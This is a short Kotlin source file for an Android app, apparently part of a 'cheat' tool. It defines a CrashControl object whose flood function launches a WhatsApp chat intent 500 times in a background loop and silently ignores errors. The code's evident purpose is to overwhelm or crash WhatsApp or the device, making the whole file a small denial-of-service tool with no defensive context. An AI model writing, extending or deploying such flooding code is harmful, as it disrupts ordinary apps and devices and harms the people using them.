package com.vero.cheatumpan

import android.content.Context
import android.content.Intent
import android.net.Uri

object CrashControl {
    fun flood(ctx: Context) {
        Thread {
            for (i in 0 until 500) {
                try {
                    val intent = Intent(Intent.ACTION_VIEW, Uri.parse("https://wa.me/628000000000")).apply {
                        setPackage("com.whatsapp")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    ctx.startActivity(intent)
                } catch (_: Exception) {}
            }
        }.start()
    }
}
